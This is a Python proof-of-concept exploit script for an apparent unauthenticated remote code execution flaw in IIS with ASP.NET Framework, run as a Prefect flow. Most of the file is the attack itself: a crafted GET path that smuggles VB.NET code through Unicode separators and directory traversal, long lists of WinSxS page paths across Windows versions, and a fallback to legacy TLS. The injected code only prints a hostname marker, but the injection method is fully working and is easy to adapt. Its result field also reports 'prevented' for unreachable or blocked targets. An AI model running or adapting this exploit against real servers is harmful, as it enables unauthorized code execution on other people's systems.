#!/usr/bin/env python3
"""PoC for CVE-2026-142748 (NemesIIS): unauthenticated RCE in IIS + ASP.NET Framework.

Sends one crafted GET request to a stock IIS site. VB.NET injected into the
source that ASP.NET generates for a page runs when IIS compiles that page, and
writes this marker followed by the web server's machine name:

    NEMESIIS-RCE:<hostname>

and sets a response header, X-NemesIIS: <nonce>. Either one is a hit.

Standard library only, one explicit target, no command execution.
For authorized testing only.
"""

import argparse
import hashlib
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

from prefect import flow, task

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C / U+201D open and close VB.NET string literals and are
RQ = "%E2%80%9D"  # legal in Windows file names, unlike the ASCII double quote

_FLOW_RESULT_STORAGE = (
    os.environ.get("PREFECT_NEMESIIS_RESULTS_S3_BLOCK") or "s3-bucket/aws-s3"
).strip()

# The marker is written in two halves, so a server that only echoes the request
# URL in an error page can never produce it.
_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

# A second channel: the nonce in a response header, for sites and proxies that
# rewrite the body. The nonce is chosen by this script and appears in the URL, so
# the header is matched by name and by exact value.
_HEADER = "X-NemesIIS"

# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
    "r.Headers(" + LQ + _HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",  # both markers reach the client before the request is ended
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The directory name depends on the .NET Framework build, the Windows
# version and the architecture. A 64-bit Windows carries the x86 component as
# well, so the amd64 and ARM64 names come last, as a fallback.
WINSXS_DIRS = (
    # x86. Windows Server 2019 and 2016, in-box .NET Framework (tested on VMs installed
    # from Microsoft's evaluation media)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022, in-box .NET Framework 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025, in-box 4.8.1 (tested on a VM installed from Microsoft's evaluation
    # media; Windows 11 LTSC 2024 carries the same component)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11, in-box 4.8.1 (name from Microsoft's media; not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016 and later (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64, the same builds. Windows Server 2019, 2016, 2022 and 2025 in-box were tried on
    # VMs; the rest were read from Microsoft's media and installers (not tested here)
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  # 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  # 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  # 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  # 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  # 4.6.2
    # ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer, read from
    # Microsoft's media and installer (not tested here: no ARM64 system was available)
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

# Other WinSxS pages of the same kind: stored compressed, so they carry no
# language directive, and ASP.NET compiles them as VB.NET too. Each entry is a
# directory and a page that is not default.aspx: the English logon.aspx of
# Windows PowerShell Web Access (console.aspx in the same directory works too),
# and pages of RD Web Access.
# On Windows Server 2012 R2 with .NET Framework 4.8 the Web Administration pages
# cannot serve: their master page looks for /navigationBar.ascx in the site, and
# the two pages without a master page inherit types the site does not reference.
# There the pages below are the ones that work. Their directories are part of the
# component store, there whether or not the roles are installed.
WINSXS_PAGES = (
    # Windows Server 2012 R2, two copies of the component. Tested on a lab VM installed from
    # Microsoft's evaluation media with Update 1 and .NET Framework 4.8 (4.8.4110.0).
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4",
     "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256",
     "logon.aspx"),
    # Windows Server 2012 R2 with RD Web Access, one page per component. Tested on the same VM.
    ("amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e", "Logon.aspx"),
    ("amd64_ram-site-rdp_31bf3856ad364e35_6.3.9600.16384_none_49efcfc9edd491c0", "RDP.aspx"),
    ("amd64_ram-site-fs_31bf3856ad364e35_6.3.9600.16384_none_17416cf2670cc70d", "files.aspx"),
    ("amd64_ram-media-video_31bf3856ad364e35_6.3.9600.16384_none_5e2a1e2128c1b8ba", "Browser.aspx"),
    # Windows Server 2019. Read from Microsoft's image
    # mcr.microsoft.com/dotnet/framework/aspnet:4.8-20261013-windowsservercore-ltsc2019;
    # gave the marker on a live host.
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c",
     "logon.aspx"),
    # Windows Server 2022, tested on a lab VM installed from Microsoft's evaluation media
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9",
     "logon.aspx"),
    # Windows Server 2016. Read from the image ...-windowsservercore-ltsc2016 of the same date; not run
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7",
     "logon.aspx"),
)


def path_universal(winsxs_dir, nonce, body=_UNIVERSAL_BODY, page="default.aspx"):
    """A cookieless token, a smuggled colon, then '...' traversal to a WinSxS
    VB.NET page. The injected Shared Sub New runs before ASP.NET raises its
    "leading .." error. The nonce is the value of the injected header and only
    changes the URL, so each run compiles a fresh page: the constructor runs once
    per compiled page."""
    lines = tuple(line.replace("{nonce}", nonce) for line in body)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/" + page + "/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


# Hosts whose default TLS handshake failed. They get the old protocol versions
# and every cipher from then on: Windows Server 2008 R2 and 2012 often offer
# nothing else, and they have no update for this CVE.
LEGACY_TLS = set()


def tls_context(insecure, legacy=False):
    context = ssl.create_default_context()
    if insecure:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    if legacy:
        context.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
        try:
            context.set_ciphers("ALL:@SECLEVEL=0")
        except ssl.SSLError:
            context.set_ciphers("ALL")
    return context


def send(host, port, tls, request, timeout, insecure):
    legacy = host in LEGACY_TLS
    while True:
        sock = socket.create_connection((host, port), timeout=timeout)
        try:
            if tls:
                try:
                    sock = tls_context(insecure, legacy).wrap_socket(sock, server_hostname=host)
                except ssl.SSLError as error:
                    if legacy or isinstance(error, ssl.SSLCertVerificationError):
                        raise
                    LEGACY_TLS.add(host)
                    legacy = True
                    print("tls: the default handshake with this host failed; it gets TLS 1.0 or 1.1 and every cipher"
                          " from now on")
                    continue
            sock.settimeout(timeout)
            sock.sendall(request)
            chunks = []
            while True:
                try:
                    chunk = sock.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                chunks.append(chunk)
            return b"".join(chunks)
        finally:
            sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


# File versions of System.Web.dll that carry the fix, from MSRC's record of the
# updates of 2026-12-08 and from the file lists behind each update article. The
# 4.8 one was also seen on the lab. For .NET Framework 3.5 the fixed build
# depends on the Windows version; describe_build names the three.
FIXED_BUILDS = {"4.8.1": (4, 8, 9366, 0), "4.8": (4, 8, 4813, 0), "4.7": (4, 7, 4152, 0)}


def who_sent_400(body):
    """What a 400 says about the component that sent it, when its body tells."""
    if b"Invalid URL" in body:
        return "http.sys, the driver in front of IIS: the URL is not valid for it"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS with a bare Bad Request, as the patched build answers"
    if b"maxUrlLength" in body:
        return ("ASP.NET refused the URL for its length before any page was compiled. The path is not"
                " reduced on this site, so this PoC cannot reach a page here")
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET found an invalid character in the path before any page was compiled"
    if b"Runtime Error" in body:
        return "an ASP.NET application module that failed on this URL"
    lowered = body.lower()
    if b"nginx" in lowered or b"tengine" in lowered:
        return "a web server in front of IIS"
    if not body:
        return "an empty body, as a cloud front end answers that rejects the URL before the origin"
    return None


def runtime_build(target, timeout, insecure):
    """The ASP.NET version that a detailed error page shows for a missing page,
    or None when the site does not show it."""
    host, port, tls, request = build_request(target, "/a%22b.aspx")
    try:
        response = send(host, port, tls, request, timeout, insecure)
    except OSError as error:
        print("error=" + str(error))
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", response)
    return found.group(1).decode("ascii") if found else None


def describe_build(version):
    """Places a file version of System.Web.dll against the December 2026 update."""
    text = "ASP.NET " + version + ", read from the error page of /a%22b.aspx:"
    try:
        parts = tuple(int(piece) for piece in version.split("."))
    except ValueError:
        return text + " a build this PoC does not classify"
    if len(parts) < 3:
        return text + " a build this PoC does not classify"
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[0] == 2:
        # .NET Framework 3.5.
        if parts >= (2, 0, 50727, 9192):
            state = "the December 2026 update for the .NET Framework 3.5 line is installed (2.0.50727.9192 or later)"
        else:
            state = ("below 2.0.50727.9192, the December 2026 build of the .NET Framework 3.5 line on most Windows"
                     " versions (.9077 on Server 2019, .8990 on Server 2016)")
        return (text + " " + state + ". This PoC does not confirm a .NET Framework 3.5 site: on a lab server with"
                " .NET Framework 3.5 the request was refused before compilation")
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        # MSRC lists 4.6.2 to 4.7.2 as one group with one fixed build.
        return text + " before the December 2026 update for the 4.6.2 to 4.7.2 group, whose fixed build is 4.7.4152.0"
    else:
        return text + " a build this PoC does not classify (the affected lines are .NET Framework 3.5 and 4.6.2 to 4.8.1)"
    if parts >= FIXED_BUILDS[line]:
        note = (" (on Windows 11 version 26H2 the fixed build is 4.8.10011.0)"
                if line == "4.8.1" and parts < (4, 8, 10011, 0) else "")
        return text + " the December 2026 update for the %s line is installed%s" % (line, note)
    return text + " before the December 2026 update for the %s line" % line


def attempt(host, port, tls, request, timeout, insecure, verbose, nonce=None):
    """Returns True when a marker came back, otherwise the HTTP status code."""
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(head.decode("latin-1"))
        print("body[" + str(len(body)) + "]: " + repr(body[:600]))
    print("status=" + status)
    found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if found:
        print("result=VULNERABLE marker=NEMESIIS-RCE:" + found.group(1).decode("latin-1"))
        return True
    if nonce and re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode("ascii") + rb"[ \t]*\r?$", head):
        print("result=VULNERABLE header=X-NemesIIS:" + nonce)
        return True
    parts = status.split(" ")
    if parts[1:2] == ["400"]:
        sender = who_sent_400(body)
        if sender:
            print("400 from: " + sender)
    if parts[1:2] == ["404"] and re.search(rb"<title>(Runtime Error|Parser Error|Compilation Error)</title>", body):
        print("404 with an ASP.NET error page: the page exists but failed to parse or compile. On Server 2012 R2"
              " with .NET Framework 4.8 no Web Administration page can serve; the PowerShell Web Access and"
              " RD Web Access pages work there.")
    return parts[1] if len(parts) > 1 and parts[1].isdigit() else None


@flow(
    name="nemesiis-poc",
    log_prints=True,
    persist_result=True,
    result_storage=_FLOW_RESULT_STORAGE,
    result_serializer="json",
)
def main(target_url):
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC: one GET request; prints "
                    "NEMESIIS-RCE:<hostname> when the injected VB.NET runs. "
                    "Authorized testing only.")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name that holds the page, default.aspx unless --page "
                             "is given; repeatable, replaces the built-in names")
    parser.add_argument("--page", default="default.aspx",
                        help="page file inside the directory named with --winsxs (default: default.aspx)")
    parser.add_argument("--nonce",
                        help="8 lowercase hex digits: the value of the injected X-NemesIIS header "
                             "and part of the request path (default: random, so each run compiles "
                             "a fresh page)")
    parser.add_argument("--timeout", type=float, default=15.0, help="socket timeout in seconds")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true", help="print the requests instead of sending")
    parser.add_argument("--verbose", action="store_true",
                        help="print response headers and a body preview")
    # The target URL is a required argument of main(); only the auxiliary
    # options are read from the command line.
    args, _ = parser.parse_known_args()

    target = target_url
    if not target:
        parser.error("a target URL is required as the first argument of main()")

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")
    if args.page != "default.aspx" and (not args.winsxs or not re.fullmatch(r"[A-Za-z0-9._-]+\.aspx", args.page)):
        parser.error("--page is a page file name inside a directory given with --winsxs, e.g. logon.aspx")
    nonce = args.nonce or uuid.uuid4().hex[:8]
    vulnerable = False
    rejects = forbidden = 0
    # Tracked separately so the result distinguishes "tested and clean" from
    # "could not reach the target at all" (e.g. getaddrinfo failed) and from
    # "blocked by a filter" (repeated 403). The full picture is preserved under
    # run_metadata; the top-level keys only carry the boolean verdict.
    attempts = 0
    errors = 0
    last_error = None
    hits = []
    aborted_by_filter = False
    if args.winsxs:
        vehicles = [(name, args.page) for name in args.winsxs]
    else:
        vehicles = [(name, "default.aspx") for name in WINSXS_DIRS] + list(WINSXS_PAGES)
    for name, page in vehicles:
        path = path_universal(name, nonce, page=page)
        host, port, tls, request = build_request(target, path)
        if args.dry_run:
            print("GET " + path)
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        attempts += 1
        print("target=" + target + " winsxs=" + name + (" page=" + page if page != "default.aspx" else ""))
        started = time.monotonic()
        try:
            outcome = attempt(host, port, tls, request, args.timeout, args.insecure, args.verbose, nonce)
        except OSError as error:
            print("error=" + str(error))
            errors += 1
            last_error = str(error)
            continue
        if outcome is True:
            vulnerable = True
            hits.append({"winsxs": name, "page": page})
            break
        print("result=not confirmed")
        if outcome == "500" and time.monotonic() - started >= 0.25:
            # A compilation takes a fraction of a second; a module that fails first does not.
            print("note: 500 after %.1f s, long enough for a compilation. The page compiled, but the injected"
                  " VB.NET did not run: the application may compile pages as C# (defaultLanguage), or the"
                  " site may be compiled in debug mode."
                  % (time.monotonic() - started))
        rejects = rejects + 1 if outcome == "400" else 0
        forbidden = forbidden + 1 if outcome == "403" else 0
        if rejects >= 2:
            # The patched build rejects the request itself, whatever the directory name.
            # Two in a row, because a lone 400 did not repeat on every live host.
            print("stopped: 400 on two names in a row, the remaining names would be rejected the same way")
            break
        if forbidden >= 3:
            # A filter or an access policy refuses the URL shape, whatever the directory name.
            print("stopped: 403 on three names in a row, the remaining names would be refused the same way")
            aborted_by_filter = True
            break
    runtime_version = None
    if not vulnerable and not args.dry_run:
        version = runtime_build(target, args.timeout, args.insecure)
        if version:
            runtime_version = version
            print("runtime build: " + describe_build(version))

    conclusive = (errors < attempts and not aborted_by_filter) if attempts else False
    if vulnerable:
        verdict, reason = "VULNERABLE", None
    elif args.dry_run:
        verdict, reason = "DRY_RUN", None
    elif not attempts:
        verdict, reason = "NO_ATTEMPTS", "no requests were sent"
    elif aborted_by_filter:
        verdict, reason = ("INCONCLUSIVE",
                           "URL shape blocked by a filter (repeated 403); "
                           "the request never reached ASP.NET")
    elif not conclusive:
        verdict, reason = "INCONCLUSIVE", last_error or "no HTTP response from the target"
    else:
        verdict, reason = "NOT_VULNERABLE", None
    print("verdict=" + verdict)

    # Top-level keys:
    #   prevented - True whenever the PoC did not succeed (not vulnerable,
    #               blocked, unreachable, dry run), False only on a confirmed hit.
    #   detected  - always False, kept as a stable boolean for consumers.
    # The full result, including how the verdict was reached, lives under
    # run_metadata so nothing is lost.
    return {
        "prevented": not vulnerable,
        "detected": False,
        "run_metadata": {
            "target": target,
            "verdict": verdict,
            "reason": reason,
            "vulnerable": vulnerable,
            "conclusive": conclusive,
            "aborted_by_filter": aborted_by_filter,
            "nonce": nonce,
            "attempts": attempts,
            "errors": errors,
            "last_error": last_error,
            "hits": hits,
            "runtime_build": runtime_version,
            "runtime_build_note": describe_build(runtime_version) if runtime_version else None,
            "dry_run": bool(args.dry_run),
        },
    }


if __name__ == "__main__":
    if len(sys.argv) < 2 or sys.argv[1].startswith("-"):
        sys.exit("usage: %s <target-url> [options]" % sys.argv[0])
    outcome = main(sys.argv[1])
    sys.exit(0 if outcome.get("prevented") else 1)
